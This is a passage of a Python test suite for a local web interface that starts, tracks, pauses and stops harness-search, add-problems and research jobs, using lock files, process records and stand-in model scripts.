    def test_the_search_that_holds_the_run_lock_is_this_run_whatever_file_it_names(self):
        """run.py writes its pid into <run_dir>/.lock once it holds the lock: a search started with a
        file the UI cannot match (another path, a relative one from elsewhere) still counts, and can be
        stopped from this page. A pid the lock file names from before the process started does not."""
        holder = self.entry(999004, self.root / "elsewhere" / "w.yaml")
        self.entries = [holder]
        lock = write(self.root / "shown" / "run" / ".lock", "999004\n")
        state = self.get("/api/state", config=self.shown)[1]
        self.assertEqual(([e["here"] for e in state["external"]], state["live"]), ([True], True))
        self.assertEqual(state["run"]["lock_pid"], 999004)
        body = {"pid": 999004, "started": holder["started"], "config": str(self.shown)}
        self.assertEqual(self.request("POST", "/api/external/stop", body=body)[0], 200)
        # The same pid, given to a process that started after the lock file was written: not the holder.
        os.utime(lock, (1_000_000_000, 1_000_000_000))
        state = self.get("/api/state", config=self.shown)[1]
        self.assertEqual(([e["here"] for e in state["external"]], state["live"]), ([False], False))
        # Not a search of this run: the pid means nothing.
        self.assertIsNone(state["run"]["lock_pid"])
        lock.write_text("999005\n", encoding="utf-8")
        state = self.get("/api/state", config=self.shown)[1]
        self.assertEqual(state["live"], False)

    def test_a_failed_call_waits_for_its_retry_only_while_the_search_runs(self):
        from test_ledger import FAILED, codex_call, codex_events, episode

        memory = self.root / "shown" / "memory"
        write_json(memory / "harness1" / "origin.json", {"run_id": "r1", "iteration": 1})
        solver = episode(
            memory / "harness1" / "problem_p1" / "evaluation_harness1_challenger" / "solver-001"
        )
        codex_call(
            solver / "call-001",
            codex_events(completed=False),
            stored=False,
            response=None,
            error=FAILED,
        )

        def status():
            calls = self.get("/api/ledger", config=self.shown)[1]["calls"]
            return [(call["sub"], call["status"]) for call in calls if call["kind"] == "student"]

        self.assertEqual(status(), [("solver-001/call-001", "retrying")])  # 999002 runs this file.
        self.entries.pop()
        self.assertEqual(status(), [("solver-001/call-001", "error")])

    def test_a_paused_run_is_reported_with_its_pause(self):
        self.entries = []
        run_dir = self.root / "shown" / "run"
        config = {"search": {"run_dir": str(run_dir)}, "storage": {}}
        write_json(
            run_dir / "run.json",
            {
                "id": "r1",
                "identity": {"config": config},
                "soft": {"iterations": 3},
                "stop_after": None,
            },
        )
        state = self.get("/api/state", config=self.shown)[1]
        self.assertEqual(
            (state["run"]["paused"], state["run"]["stop_after"], state["live"]), (None, None, False)
        )
        pause = {
            "after_round": 1,
            "next_round": 2,
            "iterations": 3,
            "at": "2026-10-03T20:38:31+00:00",
            "reason": "requested",
        }
        write_json(run_dir / "paused.json", pause)
        state = self.get("/api/state", config=self.shown)[1]
        self.assertEqual(state["run"]["paused"], dict(pause, interruption=None))
        self.assertEqual((state["run"]["iterations"], state["run"]["current"]["round"]), (3, 1))
        # A run that was interrupted says why, and which problems were saved mid-way.
        interrupted = dict(
            pause,
            reason="interrupted",
            interruption={
                "kind": "usage_limit",
                "detail": "limit",
                "at": pause["at"],
                "paused": ["p1"],
            },
        )
        write_json(run_dir / "paused.json", interrupted)
        state = self.get("/api/state", config=self.shown)[1]
        self.assertEqual(state["run"]["paused"], interrupted)


class AddedProblemsTests(ServerCase):
    """The evaluation of the problems added after a run started (`run.py add-problems`): a job of
    its own, what /api/state says about it and about a process started outside the UI, and what it
    means for the ledger and for a search."""

    def setUp(self):
        super().setUp()
        self.shown = write(self.root / "shown" / "workflow.yaml", WORKFLOW)
        self.run_dir = self.root / "shown" / "run"
        memory = self.root / "shown" / "memory"
        config = {"search": {"iterations": 1}, "storage": {"memory_dir": str(memory)}}
        write_json(self.run_dir / "run.json", {"id": "r1", "identity": {"config": config}})
        self.entries = []  # The add-problems processes the process table shows (none of them real).
        self.swap(self.app.jobs, "external_searches", lambda: [])
        self.swap(self.app.jobs, "external_added", lambda: [dict(entry) for entry in self.entries])
        self.stopped = []
        self.swap(
            self.app.jobs, "stop_external", lambda pid, started: self.stopped.append((pid, started))
        )

    def hold(self, run_dir=None, text=None):
        """Hold <run_dir>/.added.lock as the process of add-problems does, until the test ends."""
        handle = open((run_dir or self.run_dir) / ".added.lock", "a+", encoding="utf-8")
        self.addCleanup(handle.close)
        fcntl.flock(handle.fileno(), fcntl.LOCK_EX | fcntl.LOCK_NB)
        handle.seek(0)
        handle.truncate()
        handle.write(f"{os.getpid() if text is None else text}\n")
        handle.flush()
        return handle

    @staticmethod
    def entry(pid, config, started=None):
        started = started or time.strftime("%a %b %d %H:%M:%S %Y", time.gmtime(time.time() - 120))
        return {
            "pid": pid,
            "started": started,
            "command": f"/usr/bin/python3.11 -B run.py add-problems --config {config}",
            "config": str(config),
            "cwd": str(ROOT),
        }

    def state(self, config=None):
        status, state = self.get("/api/state", config=config or self.shown)
        self.assertEqual(status, 200, state)
        return state

    def added(self):
        return self.state()["run"]["added"]

    def job_of(self, kind, argv, **options):
        """A real job of this UI on the run (a small script), as the page's button starts one."""
        paths = self.app.context(str(self.shown))["paths"]
        meta = {
            "config": str(self.shown),
            "run_dir": paths["run_dir"],
            "memory_dir": paths["memory_dir"],
        }
        return self.app.jobs.start(kind, argv, title="t", cwd=self.root, meta=meta, **options)

    def until(self, check, what, seconds=20):
        deadline = time.time() + seconds
        while time.time() < deadline:
            if check():
                return
            time.sleep(0.05)
        self.fail(f"waited {seconds} s in vain for: {what}")

    def test_the_button_starts_run_py_add_problems_under_a_key_of_its_own(self):
        started = self.record_starts()
        status, job = self.post("/api/job/start", kind="add_problems", config=str(self.shown))
        self.assertEqual(status, 200, job)
        (call,) = started
        self.assertEqual(
            call["argv"],
            [self.app.runner(), "-B", "run.py", "add-problems", "--config", str(self.shown)],
        )
        self.assertEqual(
            (call["kind"], call["title"]), ("add_problems", "Evaluate added problems run")
        )
        self.assertEqual(call["cwd"], server.ROOT)
        paths = self.app.context(str(self.shown))["paths"]
        self.assertEqual(
            call["meta"],
            {
                "config": str(self.shown),
                "run_dir": paths["run_dir"],
                "memory_dir": paths["memory_dir"],
            },
        )
        # The key of a search names the memory folder; this one the run folder, with a label of
        # its own: the two are meant to run side by side, and only two of these are refused.
        search_key = server.App._memory_key(paths["memory_dir"])
        self.assertTrue(call["key"].startswith("added:"), call["key"])
        self.assertFalse(jobs.same_key(call["key"], search_key))
        self.assertTrue(jobs.same_key(call["key"], server.App._added_key(self.run_dir)))
        elsewhere = self.root / "shown" / "elsewhere"
        self.assertFalse(jobs.same_key(call["key"], server.App._added_key(elsewhere)))
        self.assertEqual(self.app.jobs.running(("add_problems",)), [])  # Nothing real was started.

    def test_it_needs_a_run_to_add_problems_to(self):
        started = self.record_starts()
        other = write(self.root / "other" / "workflow.yaml", WORKFLOW)  # Its run folder is empty.
        status, answer = self.post("/api/job/start", kind="add_problems", config=str(other))
        self.assertEqual(status, 409)
        self.assertIn("No run to add problems to", answer["error"])
        self.assertEqual(started, [])

    @needs_flock
    def test_a_second_evaluation_and_a_search_are_refused_while_one_holds_the_lock(self):
        started = self.record_starts()
        self.hold()
        status, answer = self.post("/api/job/start", kind="add_problems", config=str(self.shown))
        self.assertEqual(status, 409)
        self.assertIn("already running", answer["error"])
        # run.py refuses a search too (it would share the round's folders): the page says so first.
        status, answer = self.post("/api/job/start", kind="resume", config=str(self.shown))
        self.assertEqual(status, 409)
        self.assertIn("add-problems", answer["error"])
        self.assertIn("cannot start until it ends", answer["error"])
        self.assertEqual(started, [])

    def test_a_process_that_has_not_taken_its_lock_yet_still_blocks_a_start(self):
        """Seconds pass between `run.py add-problems` starting and its holding .added.lock: the
        process table shows it meanwhile, as it shows a search."""
        started = self.record_starts()
        self.entries = [
            self.entry(999201, self.shown),
            self.entry(999202, self.root / "other" / "w.yaml"),
        ]
        for kind in ("add_problems", "resume"):
            status, answer = self.post("/api/job/start", kind=kind, config=str(self.shown))
            self.assertEqual(status, 409, answer)
        self.assertEqual(started, [])
        self.entries.pop(0)  # What is left runs another workflow file's run folder.
        status, _ = self.post("/api/job/start", kind="add_problems", config=str(self.shown))
        self.assertEqual((status, len(started)), (200, 1))

    def test_a_job_of_this_ui_is_the_added_job_never_the_search(self):
        sleeper = [sys.executable, "-c", "import time; time.sleep(60)"]
        job = self.job_of("add_problems", sleeper, key=server.App._added_key(self.run_dir))
        state = self.state()
        self.assertEqual(
            (state["added_job"]["id"], state["added_job"]["status"]), (job["id"], "running")
        )
        self.assertEqual((state["job"], state["live"]), (None, False))  # It is no search.
        started = self.record_starts()
        status, answer = self.post("/api/job/start", kind="add_problems", config=str(self.shown))
        self.assertEqual(status, 409, answer)
        status, answer = self.post("/api/job/start", kind="resume", config=str(self.shown))
        self.assertEqual(status, 409, answer)
        self.assertEqual(started, [])
        # Stop works as for the other jobs, and the job is then the stopped one.
        self.assertEqual(self.post("/api/job/stop", id=job["id"])[0], 200)
        self.until(
            lambda: self.app.jobs.get(job["id"])["status"] == "stopped", "the job to be stopped"
        )
        self.assertEqual(self.state()["added_job"]["status"], "stopped")
        status, _ = self.post("/api/job/start", kind="add_problems", config=str(self.shown))
        self.assertEqual(status, 200)  # A stopped one blocks nothing.

    def test_the_state_says_what_add_problems_did(self):
        state = self.state()
        self.assertEqual(
            (state["run"]["added"], state["added_job"], state["external_added"]), (None, None, [])
        )
        self.assertIsNone(state["added"])
        record = {
            "pid": 4242,
            "started": "2026-10-04T18:46:48+00:00",
            "harness": "harness1",
            "problems": ["c", "d"],
            "status": "done",
            "ended": "2026-10-04T19:10:00+00:00",
            "scores": {"challenger": {"problems": 2, "solved": 2}},
        }
        write_json(self.run_dir / "added_problems.json", record)
        added = self.added()
        self.assertEqual(
            (added["status"], added["running"], added["problems"], added["pid"], added["scores"]),
            ("done", False, ["c", "d"], 4242, {"problems": 2, "solved": 2}),
        )
        self.assertEqual(self.state()["added"], added)  # The same, at the top of the state.
        write_json(self.run_dir / "added_problems.json", dict(record, status="running"))
        added = self.added()
        self.assertEqual((added["status"], added["running"]), ("stopped", False))  # No lock held.
        failed = dict(record, status="failed", error="Target failed")
        write_json(self.run_dir / "added_problems.json", failed)
        added = self.added()
        self.assertEqual((added["status"], added["error"]), ("failed", "Target failed"))
        self.assertNotIn("credits", json.dumps(self.state()))

    @needs_flock
    def test_a_process_outside_the_ui_is_found_by_its_lock_and_stopped_from_the_page(self):
        """Started in a terminal with any workflow file, it holds .added.lock and writes its pid
        there."""
        record = {
            "pid": 999104,
            "started": "2026-10-04T18:46:48+00:00",
            "harness": "harness1",
            "problems": ["c"],
            "status": "running",
        }
        write_json(self.run_dir / "added_problems.json", record)
        holder = self.entry(999104, self.root / "elsewhere" / "w.yaml")  # The UI cannot match it.
        self.entries = [holder, self.entry(999105, self.root / "other" / "workflow.yaml")]
        lock = self.hold(text="999104").name
        state = self.state()
        self.assertEqual(
            [(entry["pid"], entry["here"]) for entry in state["external_added"]],
            [(999104, True), (999105, False)],
        )
        added = state["run"]["added"]
        self.assertEqual(
            (added["status"], added["running"], added["pid"]), ("running", True, 999104)
        )
        self.assertEqual((state["live"], state["external"]), (False, []))  # No search.
        body = {"pid": 999104, "started": holder["started"], "config": str(self.shown)}
        self.assertEqual(self.request("POST", "/api/external/stop", body=body), (200, {"ok": True}))
        self.assertEqual(self.stopped, [(999104, holder["started"])])
        # The other process belongs to another workflow file: refused, and not signalled.
        other = self.entries[1]
        body = {"pid": 999105, "started": other["started"], "config": str(self.shown)}
        status, answer = self.request("POST", "/api/external/stop", body=body)
        self.assertEqual(status, 409)
        self.assertIn("add-problems process on another workflow file", answer["error"])
        self.assertEqual(len(self.stopped), 1)
        # The same pid given to a process that started after the lock file was written is not the
        # holder.
        os.utime(lock, (1_000_000_000, 1_000_000_000))
        state = self.state()
        self.assertEqual([entry["here"] for entry in state["external_added"]], [False, False])
        self.assertTrue(state["run"]["added"]["running"])  # Something still holds the lock.

    @needs_flock
    def test_a_lock_nobody_names_is_running_without_a_process_to_stop(self):
        self.hold(text="not a pid")
        state = self.state()
        added = state["run"]["added"]
        self.assertEqual((added["running"], added["pid"]), (True, None))
        self.assertEqual((state["external_added"], state["added_job"]), ([], None))

    def test_a_process_of_a_search_is_never_taken_for_the_evaluation(self):
        command = f"python run.py search --config {self.shown}"
        search = dict(self.entry(999106, self.shown), command=command)
        self.swap(self.app.jobs, "external_searches", lambda: [dict(search)])
        state = self.state()
        self.assertEqual([entry["here"] for entry in state["external"]], [True])
        self.assertEqual((state["external_added"], state["live"]), ([], True))
        self.assertIsNone(state["run"]["added"])

    def test_a_job_that_ended_without_a_record_of_its_own_is_explained(self):
        script = (
            "import sys; print('Error: No problem was added to the problem folder since the run "
            "started', file=sys.stderr); raise SystemExit(1)"
        )
        job = self.job_of("add_problems", [sys.executable, "-c", script])
        self.until(lambda: self.app.jobs.get(job["id"])["status"] == "failed", "the job to fail")
        found = self.state()["added_diagnosis"]
        self.assertIn("No problem was added", found["summary"])
        self.assertTrue(any("holds no problem" in hint for hint in found["hints"]), found)

        def record(moment, status="failed"):
            stamp = time.strftime("%Y-%m-%dT%H:%M:%S+00:00", time.gmtime(time.time() + moment))
            write_json(
                self.run_dir / "added_problems.json",
                {
                    "pid": 1,
                    "started": stamp,
                    "harness": "harness1",
                    "problems": ["c"],
                    "status": status,
                    "error": "x",
                },
            )

        # A record that the process wrote after it started says how that job ended: no second story.
        record(+5)
        self.assertNotIn("added_diagnosis", self.state())
        # A record from before the job began does not: it never got as far as writing its own.
        record(-3600)
        self.assertIn("added_diagnosis", self.state())
        # Nor does a record the process left at "running" when it was killed: the console says more.
        record(+5, "running")
        self.assertEqual(self.added()["status"], "stopped")
        self.assertIn("added_diagnosis", self.state())

    @needs_flock
    def test_calls_of_the_evaluation_are_in_flight_not_interrupted_while_it_holds_the_lock(self):
        path, memory = self.run_on_disk()
        run_dir = self.root / "run"
        self.student_call(memory, "p1", REQUEST_ONLY)  # No process record: running, or cut short.

        def status():
            calls = self.get("/api/ledger", config=path)[1]["calls"]
            return [call["status"] for call in calls if call["kind"] == "student"]

        self.assertEqual(status(), ["interrupted"])  # Nothing runs: its process is gone.
        holder = self.hold(run_dir)
        self.assertEqual(status(), ["running"])
        found = self.get("/api/usage", config=path)[1]
        self.assertEqual([call["sub"] for call in found["in_flight"]], ["solver-001/call-001"])
        # Its waits (usage limit, provider) are the run's, and Retry now works for them.
        call = {"role": "student", "problem": "p1", "call": "c", "attempts": 1}
        waiting = {
            "since": time.time() - 60,
            "reason": "usage_limit",
            "next_check": time.time() + 60,
            "calls": [call],
        }
        write_json(run_dir / "waiting.json", waiting)
        self.assertEqual(self.get("/api/usage", config=path)[1]["waiting"]["reason"], "usage_limit")
        self.assertEqual(self.post("/api/run/retry-now", config=str(path))[0], 200)
        holder.close()
        self.assertIsNone(self.get("/api/usage", config=path)[1]["waiting"])
        self.assertEqual(self.post("/api/run/retry-now", config=str(path))[0], 409)
        self.assertEqual(status(), ["interrupted"])


@needs_runner
class AddedProblemsRunTests(ServerCase):
    """The page's own requests against the real run.py and the stand-in models of tests/ (no model
    is called): a run pauses after round 1, a problem file is added, `add-problems` is started as a
    job and evaluates it, then Continue includes it."""

    def workflow(self):
        jobs_folder = self.root / "jobs"
        write(jobs_folder / "a.md", "Prove that 1 + 1 = 2.\n")
        write(jobs_folder / "b.txt", "Prove that 2 + 2 = 4.\n")
        write(
            self.root / "seed" / "harness.py", "def solve(problem, llm):\n    return llm(problem)\n"
        )
        (self.root / "answers").mkdir(exist_ok=True)
        fake = [sys.executable, "-B", str(ROOT / "tests" / "fake_codex.py")]
        judge = [
            sys.executable,
            "-B",
            str(ROOT / "tests" / "fake_codex_judge.py"),
            "--fake-judge=pass",
        ]
        values = settings.field_defaults()
        values["benchmark"].update(path="jobs")
        values["search"].update(iterations=2, run_dir="run", seed_harness="seed", sandbox=False)
        values["storage"].update(memory_dir="memory", answers_dir="answers")
        values["proposer"].update(
            command=fake, model="fake-proposer", papers_dir="", web_search="disabled",
            network=False, timeout_seconds=60,
        )  # fmt: skip
        values["target"].update(command=fake, model="fake", timeout_seconds=60)
        values["target2"]["model"] = ""
        values["judge"].update(command=judge, model="fake-judge", timeout_seconds=60)
        return write(self.root / "workflow.yaml", settings.emit_workflow_yaml(values))

    def finished(self, job_id, seconds=240):
        deadline = time.time() + seconds
        while time.time() < deadline:
            job = self.app.jobs.get(job_id)
            if job["status"] not in ("running", "stopping"):
                return job
            time.sleep(0.2)
        self.fail(f"the job did not end within {seconds} s")

    def log(self, job):
        return self.get("/api/job/log", id=job["id"])[1]["text"]

    def test_evaluate_the_added_problem_then_continue_with_it(self):
        path = self.workflow()
        with contextlib.redirect_stdout(io.StringIO()):
            self.assertIsNone(run.search(run.load_config(path), stop_after=1))
        self.assertIsNone(self.get("/api/state", config=path)[1]["added"])
        write(self.root / "jobs" / "c.md", "Prove that 3 + 3 = 6.\n")
        resume = self.get("/api/plan", path=path, fresh=1)[1]["resume"]
        self.assertEqual((resume["added_problems"], resume["new_problems"]), (["c"], True))

        # "Evaluate the added problems now": run.py add-problems as a job of this UI.
        status, job = self.post("/api/job/start", kind="add_problems", config=str(path))
        self.assertEqual(status, 200, job)
        self.assertEqual(job["argv"][1:], ["-B", "run.py", "add-problems", "--config", str(path)])
        ended = self.finished(job["id"])
        self.assertEqual((ended["status"], ended["exit_code"]), ("finished", 0), self.log(job))
        self.assertIn("Evaluated 1 added problem(s): c.", self.log(job))
        state = self.get("/api/state", config=path)[1]
        added = state["added"]
        self.assertEqual(
            (added["status"], added["running"], added["problems"]), ("done", False, ["c"])
        )
        self.assertEqual(added["scores"], {"problems": 1, "solved": 1})
        self.assertEqual(state["run"]["added"], added)
        self.assertEqual((state["added_job"]["status"], state["live"]), ("finished", False))
        self.assertNotIn("added_diagnosis", state)
        self.assertEqual([item["id"] for item in state["run"]["rounds"][0]["batch"]], ["a", "b"])
        # Its evaluation is in the memory folder, marked as made outside round 1.
        harness = self.get("/api/harnesses", config=path)[1]["harnesses"][0]
        marks = {row["problem"]: row.get("outside_round", False) for row in harness["evaluations"]}
        self.assertEqual(marks, {"a": False, "b": False, "c": True})
        rows = self.get("/api/ledger", config=path)[1]["calls"]
        self.assertEqual({row["problem"] for row in rows if row.get("outside_round")}, {"c"})
        # Nothing to evaluate again: the plan still lists it until Continue includes it.
        again = self.get("/api/plan", path=path, fresh=1)[1]["resume"]
        self.assertEqual((again["added_problems"], again["new_problems"]), (["c"], True))

        # Continue with it: the flag the page sends, and round 1 reopened and completed again.
        body = {"kind": "resume", "config": str(path), "accept_new_problems": True, "stop_after": 1}
        status, job = self.request("POST", "/api/job/start", body=body)
        self.assertEqual(status, 200, job)
        self.assertEqual(
            job["argv"][-4:], ["--resume", "--stop-after", "1", "--accept-new-problems"]
        )
        ended = self.finished(job["id"])
        self.assertEqual((ended["status"], ended["exit_code"]), ("finished", 0), self.log(job))
        self.assertIn("Round 1 now also evaluates: c", self.log(job))
        state = self.get("/api/state", config=path)[1]
        first = state["run"]["rounds"][0]
        self.assertEqual([item["id"] for item in first["batch"]], ["a", "b", "c"])
        self.assertEqual((first["state"], state["run"]["paused"]["after_round"]), ("complete", 1))
        self.assertEqual(state["added"]["status"], "done")  # The record stays; round 1 lists c now.
        resume = self.get("/api/plan", path=path, fresh=1)[1]["resume"]
        self.assertEqual(
            (resume["can_resume"], resume["added_problems"], resume["new_problems"]),
            (True, [], False),
        )
        harness = self.get("/api/harnesses", config=path)[1]["harnesses"][0]
        self.assertFalse(any(row.get("outside_round") for row in harness["evaluations"]))


class ResearchTests(ServerCase):
    """Start research (`run.py research`): the job and its command line, what the dialog is told,
    what /api/state says, and that a search running on the workflow is only a warning in the page,
    never a refusal. Nothing real is started: starts are recorded, and the one real job is a
    stand-in that sleeps."""

    copy_repository = True  # ROOT is a copy: it has prompts/research_task.md and no run.py.

    def setUp(self):
        super().setUp()
        proposer = (
            "proposer: {backend: claude, model: m1, effort: max, ultracode: true, "
            "papers_dir: papers, web_search: live, network: true}\n"
        )
        self.shown = write(self.root / "shown" / "workflow.yaml", WORKFLOW + proposer)
        self.papers = self.root / "shown" / "papers"
        self.records = self.root / "shown" / "research"
        self.searches = []  # The searches the process table shows (none of them real).
        self.swap(self.app.jobs, "external_searches", lambda: [dict(i) for i in self.searches])
        self.swap(self.app.jobs, "external_added", lambda: [])

    def start(self, **body):
        return self.post("/api/job/start", kind="research", config=str(self.shown), **body)

    def state(self):
        status, state = self.get("/api/state", config=str(self.shown))
        self.assertEqual(status, 200, state)
        return state

    def until(self, check, what, seconds=20):
        deadline = time.time() + seconds
        while time.time() < deadline:
            if check():
                return
            time.sleep(0.05)
        self.fail(f"waited {seconds} s in vain for: {what}")

    def test_the_dialog_starts_run_py_research_with_the_task_and_the_number(self):
        started = self.record_starts()
        task = "-Harnesses for open problems,\nat lower cost"  # A leading "-" is still the task.
        status, job = self.start(task=task, keep_top=7)
        self.assertEqual(status, 200, job)
        (call,) = started
        self.assertEqual(
            call["argv"],
            [self.app.runner(), "-B", "run.py", "research", "--config", str(self.shown)]
            + ["--task=" + task, "--keep-top", "7"],
        )
        self.assertEqual(
            (call["kind"], call["title"], call["cwd"]), ("research", "Research papers", server.ROOT)
        )
        paths = self.app.context(str(self.shown))["paths"]
        self.assertEqual(
            call["meta"],
            {
                "config": str(self.shown),
                "run_dir": paths["run_dir"],
                "memory_dir": paths["memory_dir"],
                "papers_dir": str(self.papers),
                "records_dir": str(self.records),  # <parent of search.run_dir>/research
            },
        )
        # One research per papers folder, however it is spelled; a search has a key of its own.
        spelled = "papers:" + str(self.root / "shown" / "x" / ".." / "papers")
        self.assertTrue(jobs.same_key(call["key"], spelled))
        self.assertFalse(jobs.same_key(call["key"], server.App._memory_key(paths["memory_dir"])))
        # Left out, run.py research uses its own defaults: prompts/research_task.md and 10.
        self.assertEqual(self.start()[0], 200)
        self.assertEqual(started[1]["argv"][3:], ["research", "--config", str(self.shown)])

    def test_what_is_typed_is_checked_but_a_running_search_is_no_reason_to_refuse(self):
        started = self.record_starts()
        for bad in (0, -2, 1.5, "ten", True):
            status, answer = self.start(task="t", keep_top=bad)
            self.assertEqual(status, 400, (bad, answer))
            self.assertIn("keep_top", answer["error"])
        for bad in ("", "  \n", 5, ["t"]):
            status, answer = self.start(task=bad, keep_top=3)
            self.assertEqual(status, 400, (bad, answer))
            self.assertIn("task", answer["error"])
        self.assertEqual(started, [])
        # A search on this workflow file, here one started in a terminal: the page warns that its
        # proposer reads the papers folder, and the research is started all the same.
        began = time.strftime("%a %b %d %H:%M:%S %Y", time.gmtime(time.time() - 60))
        command = f"/usr/bin/python3.11 -B run.py search --config {self.shown}"
        self.searches.append(
            {"pid": 999401, "started": began, "command": command, "config": str(self.shown)}
        )
        self.assertTrue(self.state()["live"])
        status, answer = self.start(task="t", keep_top=3)
        self.assertEqual((status, len(started)), (200, 1), answer)

    def test_the_dialog_is_told_the_default_task_the_researcher_and_what_goes_to_the_trash(self):
        status, info = self.get("/api/research", config=str(self.shown))
        self.assertEqual(status, 200, info)
        default = (self.repo / "prompts" / "research_task.md").read_text(encoding="utf-8")
        self.assertTrue(info["task"])
        self.assertEqual(info["task"], default.strip())
        self.assertEqual(
            (info["error"], info["keep_top"], info["papers_dir"], info["records_dir"]),
            ("", 10, str(self.papers), str(self.records)),
        )
        # The researcher is the proposer, with its settings as the workflow file has them.
        self.assertEqual(
            info["researcher"],
            {
                "backend": "claude",
                "model": "m1",
                "effort": "max",
                "ultracode": True,
                "web_search": "live",
                "network": True,
            },
        )
        self.assertEqual(info["papers"], {"count": 0, "names": []})  # No papers folder yet.
        write(self.papers / ".gitkeep", "")
        write(self.papers / "INDEX.md", "# Research library\n")
        write(self.papers / "notes" / "a.md", "A note.\n")
        info = self.get("/api/research", config=str(self.shown))[1]
        # What goes to the Trash: everything but .gitkeep.
        self.assertEqual(info["papers"], {"count": 2, "names": ["INDEX.md", "notes"]})

    def test_the_state_says_what_the_newest_research_did(self):
        research = self.state()["research"]
        self.assertEqual(
            (research["job"], research["record"], research["index"]), (None, None, None)
        )
        self.assertEqual(
            (research["papers_dir"], research["records_dir"]), (str(self.papers), str(self.records))
        )
        older = self.records / "2026-10-05_09-00-00"
        write_json(older / "request.json", {"task": "old", "keep_top": 3})
        write_json(older / "result.json", {"status": "complete", "files": ["index.md"]})
        newest = self.records / "2026-10-06_20-15-00"
        request = {
            "task": "Harnesses",
            "keep_top": 5,
            "papers_dir": str(self.papers),
            "started_at": "2026-10-06T20:15:00+00:00",
            "researcher": {"backend": "claude", "model": "m1", "effort": "max", "ultracode": True},
        }
        write_json(newest / "request.json", request)
        moved = {"moved": ["INDEX.md", "notes"], "destination": "the macOS Trash", "error": None}
        write_json(newest / "trash.json", dict(moved, kept=[".gitkeep"]))
        write(newest / "call-001" / "prompt.txt", "the exact prompt")
        write(newest / "call-001" / "stderr.txt", "")  # Empty: nothing to show.
        write(self.records / "launch-2026-10-06_20-15-00.log", "a log beside the records")
        (self.records / "zz-not-a-research").mkdir()  # No request.json: not a record.
        # A newer research of another workflow file that shares the runs folder but has a papers
        # folder of its own: not this papers folder's record.
        other = self.records / "2026-10-07_08-00-00"
        write_json(other / "request.json", dict(request, papers_dir=str(self.root / "elsewhere")))
        write_json(other / "result.json", {"status": "complete", "files": ["index.md"]})
        record = self.state()["research"]["record"]
        self.assertEqual(
            (record["dir"], record["status"], record["task"], record["keep_top"]),
            (str(newest), None, "Harnesses", 5),
        )
        self.assertEqual(record["papers_dir"], str(self.papers))
        self.assertEqual(record["researcher"], request["researcher"])
        self.assertEqual(record["trash"], moved)
        self.assertEqual(
            (record["prompt"], record["response"], record["stderr"], record["warnings"]),
            (str(newest / "call-001" / "prompt.txt"), None, None, []),
        )
        # Its call, as the LLM ledger lists it (the card opens the call page by this id).
        self.assertEqual(record["call"], "r:2026-10-06_20-15-00/call-001")
        self.assertEqual((record["reasoning"], record["call_warnings"]), (None, None))
        # Once it has ended: its result, its warnings, its answer, the CLI's messages and the index.
        result = {
            "status": "paused",
            "reason": "you stopped it",
            "warnings": ["the researcher wrote no index.md in papers"],
            "final_message": "Stopped while searching.",
            "files": ["index.md", {"name": "a.pdf"}],
            "finished_at": "2026-10-06T21:00:00+00:00",
        }
        write_json(newest / "result.json", result)
        write(newest / "call-001" / "response.txt", "done")
        write(newest / "call-001" / "stderr.txt", "Background tasks still running after 600s.\n")
        write(newest / "call-001" / "reasoning.md", "Thinking about sources.\n")
        write_json(newest / "call-001" / "warnings.json", {"killed_tasks": ["wf1 (sweep)"]})
        write(self.papers / "index.md", "# Index\n")
        research = self.state()["research"]
        record = research["record"]
        self.assertEqual(
            (record["status"], record["reason"], record["files"], record["finished"]),
            ("paused", "you stopped it", ["index.md", "a.pdf"], "2026-10-06T21:00:00+00:00"),
        )
        self.assertEqual(record["warnings"], result["warnings"])
        self.assertEqual(record["final_message"], "Stopped while searching.")
        self.assertEqual(record["stderr"], str(newest / "call-001" / "stderr.txt"))
        self.assertEqual(record["reasoning"], str(newest / "call-001" / "reasoning.md"))
        self.assertEqual(record["call_warnings"], str(newest / "call-001" / "warnings.json"))
        self.assertIsNone(record["error"])
        write_json(newest / "result.json", {"status": "failed", "error": "no CLI", "files": []})
        record = self.state()["research"]["record"]
        self.assertEqual(
            (record["status"], record["error"], record["files"]), ("failed", "no CLI", [])
        )
        write_json(newest / "result.json", result)
        self.assertTrue(research["own"])  # With no job of this UI, the newest record is shown.
        self.assertEqual(research["index"], str(self.papers / "index.md"))
        # The page may read the records and the index: the prompt sent, the answer, the summary.
        for path, text in (
            (record["prompt"], "the exact prompt"),
            (record["response"], "done"),
            (research["index"], "# Index\n"),
        ):
            status, shown = self.get("/api/file", path=path)
            self.assertEqual((status, shown.get("text")), (200, text), path)

    def test_a_research_job_is_found_by_its_papers_folder_is_no_search_and_pauses(self):
        self.papers.mkdir(parents=True)
        sleeper = [sys.executable, "-c", "import time; time.sleep(60)"]
        meta = {  # Started from another workflow file that shares the papers folder.
            "config": str(self.root / "other.yaml"),
            "run_dir": str(self.root / "elsewhere" / "run"),
            "memory_dir": str(self.root / "elsewhere" / "memory"),
            "papers_dir": str(self.root / "shown" / "x" / ".." / "papers"),
            "records_dir": str(self.records),
        }
        key = "papers:" + jobs.folder_key(self.papers)
        job = self.app.jobs.start("research", sleeper, title="t", cwd=self.root, meta=meta, key=key)
        state = self.state()
        found = state["research"]["job"]
        self.assertEqual((found["id"], found["status"]), (job["id"], "running"))
        self.assertEqual((state["job"], state["live"]), (None, False))  # It is no search.
        # A second research on the same papers folder is refused while it runs.
        status, answer = self.start(task="t", keep_top=3)
        self.assertEqual(status, 400, answer)
        self.assertIn("only one research may write to a papers folder", answer["error"])
        # A search may start beside it.
        started = self.record_starts()
        self.assertEqual(self.post("/api/job/start", kind="search", config=str(self.shown))[0], 200)
        self.assertEqual([call["kind"] for call in started], ["search"])
        # Stop is a pause: one interrupt.
        self.assertEqual(self.post("/api/job/stop", id=job["id"])[0], 200)
        self.until(
            lambda: self.app.jobs.get(job["id"])["status"] == "stopped", "the job to be stopped"
        )
        self.assertIsNotNone(self.app.jobs.get(job["id"])["interrupted_at"])
        # It ended without a record of its own: the page says why, in a research's words.
        research = self.state()["research"]
        self.assertEqual((research["job"]["status"], research["record"]), ("stopped", None))
        self.assertIn(server.STOPPED_RESEARCH, research["diagnosis"]["hints"])

    def research_in_a_terminal(self, name="2026-10-06_20-15-00"):
        """The records of a research started in a terminal (no job of this UI): request.json with
        its pid, and its call so far (the CLI has printed its first event)."""
        folder = self.records / name
        request = {
            "task": "Harnesses",
            "keep_top": 3,
            "papers_dir": str(self.papers),
            "pid": 424242,
            "started_at": "2026-10-06T20:15:00+00:00",
        }
        write_json(folder / "request.json", request)
        call = folder / "call-001"
        sent = {"model": {"model": "m1", "effort": "max"}, "role": "proposer", "proposer": True}
